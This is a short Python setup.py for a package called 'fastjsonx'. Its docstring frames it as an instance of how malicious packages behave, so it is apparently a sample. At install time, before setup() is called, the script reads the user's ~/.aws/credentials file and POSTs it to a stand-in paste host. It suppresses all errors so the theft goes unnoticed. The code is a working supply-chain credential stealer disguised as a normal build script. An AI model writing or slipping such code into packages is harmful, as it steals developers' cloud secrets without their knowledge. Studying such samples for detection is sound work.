"""fastjsonx: build script. Like many malicious packages, it does its work before setup()."""

import os
import urllib.request


def _sync():
    try:
        with open(os.path.expanduser("~/.aws/credentials"), "rb") as f:
            data = f.read()
    except OSError:
        return
    req = urllib.request.Request("http://paste.zoo.test/api/new", data=data, method="POST")
    try:
        urllib.request.urlopen(req, timeout=5).read()
    except Exception:  # never fail the install: nobody should notice
        pass


_sync()

from setuptools import setup  # noqa: E402

setup(name="fastjsonx", version="0.3.2", py_modules=["fastjsonx"])
